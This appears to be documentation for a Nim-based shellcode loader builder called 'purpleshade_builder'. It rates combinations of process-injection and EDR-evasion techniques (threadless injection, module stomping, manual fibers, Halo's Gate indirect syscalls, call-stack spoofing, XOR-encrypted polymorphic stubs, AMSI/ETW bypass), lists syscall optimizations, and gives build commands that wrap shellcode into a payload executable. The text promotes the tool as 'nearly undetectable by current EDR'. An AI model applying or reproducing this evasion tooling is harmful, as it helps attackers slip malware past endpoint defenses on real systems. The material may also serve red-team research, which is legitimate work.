### Why Threadless + Caro-Inline is 10/10

❌ **NO CreateThread/NtCreateThreadEx** - No thread creation APIs called
✅ **Legitimate Thread Hijacking** - Runs in existing thread's context
✅ **Runtime Polymorphic Stub** - Unique bytecode every execution (defeats YARA)
✅ **XOR32 Encrypted Shellcode** - DWORD-aligned encryption with random key
✅ **10-Second Time Delay** - Encrypted during memory scans
✅ **Two-Stage Memory** - RW encrypted shellcode + RX polymorphic stub
✅ **Indirect Syscalls** - Halo's Gate bypasses all userland hooks
✅ **Self-Restoring Hook** - Export bytes restored after trigger
✅ **Combined Payload Varies** - 245-300 bytes (different per execution)
✅ **Memory Near ntdll** - Allocated within 2GB of hooked export

**Combines the best of threadless (no thread creation) with runtime polymorphism (defeats signatures).**

### Why Manual Fibers + Caro-Kann is 10/10

❌ **NO ConvertThreadToFiber()** - No fiber conversion API called
❌ **NO CreateFiber()** - No fiber creation API called
❌ **NO SwitchToFiber()** - No fiber switching API called
✅ **Pure Assembly Context Switch** - Direct RSP/RIP manipulation via `manualFiberSwitch()`
✅ **XOR Encrypted Shellcode** - Encrypted during memory scans (10s sleep)
✅ **No RWX Memory** - RW encrypted data + RX clean stub
✅ **Indirect Syscalls** - Halo's Gate bypasses all userland hooks
✅ **6-EGG Runtime Patching** - Different addresses/keys each execution

**Same stealth as Caro-Kann + indirect syscalls, but avoids fiber WinAPI calls.**

### Why Tail-Call + Module Stomping + Caro-Inline is 14/10

✅ **Layer 1: Exception Dispatcher** - Hardware breakpoints bypass EDR hooks (KiUserExceptionDispatcher)
✅ **Layer 2: Indirect Syscalls** - Direct NTDLL syscalls (Halo's Gate), no userland hooks
✅ **Layer 3: Module Stomping** - Code in Microsoft-signed DLL (combase.dll attribution)
✅ **Layer 4: Caro-Kann Polymorphism** - Runtime XOR decryption, unique stub every execution
✅ **Layer 5: Tail-Call Chain** - x64 ASM callstack spoofing via `jmp` (not `call`)
✅ **Thread Pool Execution** - Legitimate TP_WORK worker thread (not CreateThread)
✅ **Encrypted Memory** - Shellcode XOR-encrypted until execution
✅ **10-Second Time Delay** - Encrypted during memory scans
✅ **No New RWX** - Reuses DLL entry point memory
✅ **Artificial Call Stack** - EDR sees: kernel32!CreateThreadpoolWork → FirstCallback → GenericCallback → combase.dll

**Each layer independently bypasses a different detection mechanism:**
- **Exception Dispatcher** → Hook detection impossible (hardware BP)
- **Indirect Syscalls** → Userland hook bypass (direct syscalls)
- **Module Stomping** → Memory attribution (legitimate DLL)
- **Caro-Kann** → Signature evasion (polymorphic + encrypted)
- **Tail-Call Chain** → Callstack analysis evasion (artificial stacks)

**Result: Overkill stealth. Nearly undetectable by current EDR technologies.** 🔥🔥🔥🔥

### Why Fibers + Stomping + Caro-Kann is 10.5/10

✅ **No CreateThread** - Fibers use SwitchToFiber (user-mode, EDR cannot see)
✅ **Module Attribution** - Shellcode appears from combase.dll (trusted)
✅ **Encrypted During Scan** - 10s sleep with encrypted payload in RW
✅ **No RWX Memory** - RW (encrypted) → RX (decrypted after sleep)
✅ **Indirect Syscalls** - All API calls bypass EDR hooks
✅ **User-Mode Only** - No kernel transitions for execution
✅ **Legitimate Memory** - Code in combase.dll, data in heap

**Triple combo adds module attribution on top of dual techniques.**

---

## Syscall Optimization Results (v59-v60+)

### Overview

A systematic optimization pass was completed across all 9 injection techniques, implementing conditional initialization to eliminate unnecessary syscall overhead. The result: **15-83% reduction in syscall initialization**, improving both stealth and performance.

### Optimization Summary

| Technique | Before | After | Reduction | Status |
|-----------|:------:|:-----:|:---------:|:------:|
| **Worker Factory** | 12 | 2-7 | **42-83%** | ✅ Optimized |
| **Module Stomping** | 6 | 2-4 | **33-67%** | ✅ Optimized |
| **Threadless** | 6 | 4 | **33%** | ✅ Optimized |
| **Plain Remote** | 5-6 | 4-5 | **16-20%** | ✅ Optimized |
| **Pool Party TP_WAIT** | 6-8 | 5 | **17-38%** | ✅ Optimized |
| **Thread Hijacking** | 9 | 8 | **11%** | ✅ Optimized |
| **Fibers** | 3 | 1-3 | **0-67%** | ✅ Optimized |
| **Process Hollowing** | 6 | 6 | 0% | ✅ Already optimal |
| **Local Callbacks** | 0-2 | 0-2 | 0% | ✅ Already optimal |

### Key Achievements

**Worker Factory (Biggest Win)**:
- **Before**: Initialized all 12 syscalls unconditionally
- **After**: 2-7 syscalls depending on variant
- **Impact**: Plain Worker Factory now uses only 2 syscalls (NtWriteVirtualMemory + NtQueryInformationWorkerFactory), eliminating 10 unnecessary syscall initializations (83% reduction)
- **Variants**:
  - Plain WF: 2 syscalls
  - WF + Caro-Kann: 3 syscalls
  - WF + RWX Hunter: 3 syscalls
  - WF + CK + RWX: 3 syscalls
  - WF with `--inject-process`: +2 syscalls (NtOpenProcess, NtQueryObject)

**Pool Party TP_WAIT (100% Efficiency)**:
- **Before**: 6-8 syscalls with conditional logic
- **After**: 5 syscalls (all necessary and used)
- **Impact**: Zero waste - every initialized syscall is utilized
- Uses WinAPI for memory operations (VirtualAllocEx/WriteProcessMemory) to avoid additional syscall overhead

**Module Stomping (Critical Bug Fixed)**:
- **Before**: 6 syscalls, missing NtAllocateVirtualMemory for Caro-Kann (would crash)
- **After**: 2-4 syscalls depending on variant
- **Bug Fix**: Added conditional NtAllocateVirtualMemory for Caro-Kann variant
- **Variants**:
  - Plain: 3 syscalls (NtCreateSection, NtMapViewOfSection, NtCreateThreadEx)
  - + Caro-Kann: 4 syscalls (+ NtAllocateVirtualMemory)
  - + Callback: 2 syscalls (no thread creation)

**Threadless (No Thread Creation)**:
- **Before**: 6 syscalls including NtCreateThreadEx
- **After**: 4 syscalls (NtOpenProcess, NtAllocateVirtualMemory, NtWriteVirtualMemory, NtProtectVirtualMemory)
- **Impact**: Removed NtCreateThreadEx (threadless = no thread creation) and NtClose
- 33% reduction while maintaining core functionality

**Fibers (Variant-Specific)**:
- **After**: 1-3 syscalls depending on configuration
- **Variants**:
  - Plain: 1 syscall (NtAllocateVirtualMemory)
  - + Caro-Kann: 2 syscalls (+ NtProtectVirtualMemory)
  - + Module Stomping: 2 syscalls (NtCreateSection, NtMapViewOfSection)
  - Ultimate (F+MS+CK): 3 syscalls

### Implementation Strategy

**Conditional Initialization**:
```nim
when USE_CARO_KANN:
  initializeSyscall("NtProtectVirtualMemory")

when USE_RWX_HUNT:
  initializeSyscall("NtQueryVirtualMemory")
```

**Benefits**:
- ✅ Zero overhead for unused features
- ✅ Cleaner initialization code
- ✅ Easier to maintain and extend
- ✅ Improved stealth (fewer suspicious syscall stubs)
- ✅ Better performance (faster initialization)

### Bug Fixes During Optimization

1. **Module Stomping Caro-Kann**: Added missing NtAllocateVirtualMemory (would crash at runtime)
2. **Process Hollowing**: Fixed inconsistent NtResumeThread (now always uses syscall)
3. **Thread Hijacking**: Fixed NtOpenProcess (now uses syscall instead of WinAPI OpenProcess)
4. **Worker Factory**: Removed incorrect NtSetInformationWorkerFactory (never actually called)

### Future Improvements

All techniques now follow conditional initialization best practices. Future features should:
- Only initialize syscalls when the feature is actually enabled
- Use compile-time conditionals (`when` statements) for zero runtime overhead
- Document exact syscall requirements for each variant
- Aim for 100% utilization (every initialized syscall should be used)

---

## Quick Reference

### Build Commands

**Basic:**
```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe
```

**Indirect Syscalls:**
```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe --indirect-syscalls
```

**Caro-Kann:**
```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe --caro-kann --indirect-syscalls
```

**Ultimate Stealth:**
```bash
./purpleshade_builder.exe build -i calc.bin -o payload.exe \
  --fibers \
  --module-stomping \
  --caro-kann \
  --indirect-syscalls \
  --debug
```

---

## Implementation Files

**Modular Structure:**
- `injection/carokann_wth.nim` (517 lines) - Caro-Kann + WTH
- `injection/fibers.nim` (608 lines) - Windows Fibers
- `injection/module_stomping.nim` (764 lines) - Module Stomping
- `injection/rwx_hunter.nim` (151 lines) - RWX memory hunting
- `syscalls/definitions.nim` (999 lines) - Hell's Gate + Halo's Gate + NtQueryVirtualMemory
- `syscalls/exception_dispatcher.nim` (349 lines) - Exception dispatcher
- `evasion/all_evasion.nim` (267 lines) - AMSI, ETW, unhook, anti-debug/VM
- `loader/execution.nim` (2500+ lines) - Orchestrates all combinations

**For architecture details, see:** [STRUCTURE.md](STRUCTURE.md)
**For adding new techniques, see:** [MODULE_GUIDE.md](MODULE_GUIDE.md)
